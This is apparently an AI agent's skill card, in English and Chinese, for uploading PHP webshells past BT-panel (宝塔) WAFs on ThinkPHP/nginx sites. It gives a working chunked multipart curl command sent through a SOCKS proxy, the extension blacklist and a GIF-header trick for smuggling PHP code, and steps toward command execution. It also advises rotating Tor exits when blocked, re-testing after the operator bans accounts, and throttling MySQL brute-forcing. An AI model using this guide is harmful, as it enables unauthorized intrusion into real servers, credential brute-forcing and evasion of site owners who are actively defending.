---
name: chunked-multipart-waf-bypass
aliases: ["上传被WAF拦了", "分块传能过WAF吗", "multipart被拦怎么绕", "chunked上传绕过"]
description: Use when a WAF blocks upload bodies; chunked bypass.
---

# Chunked multipart WAF bypass → upload shell

## When to load
- ThinkPHP / 宝塔 (BT panel) / nginx target where a body with `<?php` or a `.php` filename gets 403 or a dropped connection.
- There is an upload endpoint (often unauthenticated, e.g. `/api/common/upload`) and the goal is `whoami`/`id`.
- Any time you are about to conclude "upload is filtered" — re-test through this primitive first.

## Core primitive (verified 2026-11)
`Transfer-Encoding: chunked` + `multipart/form-data`: 宝塔 WAF does **not** inspect the body, while PHP-FPM still parses parts into `$_FILES`/`$_POST`. The same body without chunking is dropped (`PROTOCOL_ERROR`) or 403.

```bash
curl -sSk --socks5-hostname 127.0.0.1:9075 \
  -H "Host: <vhost>" \
  -H "Content-Type: multipart/form-data; boundary=B" \
  -H "Transfer-Encoding: chunked" \
  --data-binary @body.bin \
  https://<origin-ip>/api/common/upload
```

Build `body.bin` in Python (`scripts/chunked_upload.py`). Body must be raw multipart bytes; chunk boundaries do not matter for the bypass.

**Negative results that save time:** chunked `application/x-www-form-urlencoded` does NOT populate `$_POST`; chunked JSON does not reach the app either. Only multipart survives chunking — do not try to smuggle JSON params this way.

## Extension mapping (measured on a TP6 upload endpoint)
- allowed: `jpg png gif webp bmp txt css xml svg js zip pdf doc docx mp4 pht phtm pht5 inc`
- app blacklist (case-insensitive): `php php3 php4 php5 php7 php8 phtml phar phps`
- unknown extension → saved as `.file`
- saved name = `md5(content).<ext>` — the basename is not controllable
- null byte: C-level `pathinfo` truncates (`a.ph\x00p` → `.ph`) but the pre-null extension is what the blacklist sees, so `a.php\x00x` is still rejected
- content check is `getimagesize`-style: `GIF89a` + `<?php ... ?>` passes and the PHP bytes survive intact (verified by re-download)

## The landing problem — upload ≠ RCE
nginx usually only hands `\.php$` to PHP-FPM. After every successful upload, **fetch the file back**:
- `application/octet-stream` + source body → not executed; the primitive is stranded.
- Check `.pht/.phtm/.pht5/.inc` on every origin IP and every vhost before claiming a shell. A `.inc` 403 can be a WAF URL rule, not proof of execution.

## Verification discipline (user challenged unverified claims — do this)
- A 403 on `/config/database.php` does **not** prove the file exists. Request `/config/<random>.php` on the same host: if both drop/403, it is a blanket WAF rule; only mark the file as existing when a nonexistent control path behaves differently (e.g. `foo.txt` → 404 while `database.php` → 403).
- WAF behaviour varies per circuit: the same path can return 403 once and `PROTOCOL_ERROR`/timeout later. Record what actually came back; label inferences as inferences in reports.
- URL-ish parameters (upload `site=`, avatar, image fields) are usually string concatenation, not SSRF. Prove it: point them at your listener and check both the listener log and response timing before writing "SSRF".

## Pitfalls
- `pkill -f "<script>.py"` matches your own shell command line and self-kills the terminal. Kill by PID, or use `ps -eo pid,args | awk '/pattern/ && !/awk/'`.
- `.shtml`（SSI `#include` / `#exec`）不在白名单：实测返回 `Uploaded file format is limited` —— SSI 备胎先验证扩展名，别直接造 payload。
- 连续 300+ 请求打同一 WAF 会收到 `444` 并断整条电路（实测 Tor 出口直接死）：分批 + 退避，必要时换出口再继续。
- Never brute a production MySQL with 40 threads: `2013 Lost connection during query` = connection saturation and can take the customer's app down. 5–10 threads max; stop on the first 2013.
- Account bans (`禁止登录`, `您已经被冻结`, invite code invalidated) mean the operator reacted. Re-test unauthenticated endpoints afterwards — they often still work after accounts are banned.
- `site`/CDN-prefix params that only alter a `fullurl` field are display-only; do not build a write-path theory on them without a file-landing test.

## Support files
- `scripts/chunked_upload.py` — re-runnable chunked multipart uploader (host/ip/path/filename/payload as args).
- `scripts/cdp_eval.py` — drive a headless Chrome over raw CDP when `browser_exec` cannot attach (start Chrome with `--remote-debugging-port=9222`).

---

## 脚本清单

本卡自带 2 个脚本（`scripts/` 目录），全部可 `-h` / `--help` 查看参数。

| 文件 | 用途 |
|---|---|
| `cdp_eval.py` | Raw CDP driver: evaluate JS in a headless Chrome tab. |
| `chunked_upload.py` | Chunked-multipart uploader that bypasses body-inspecting WAFs (宝塔 etc.). |

```bash
cd /root/.hermes/skills/security/chunked-multipart-waf-bypass/scripts
for f in *.py *.sh; do [ -e "$f" ] || continue; echo "=== $f"; head -3 "$f" | sed -n "/^#/p" | head -2; done
```
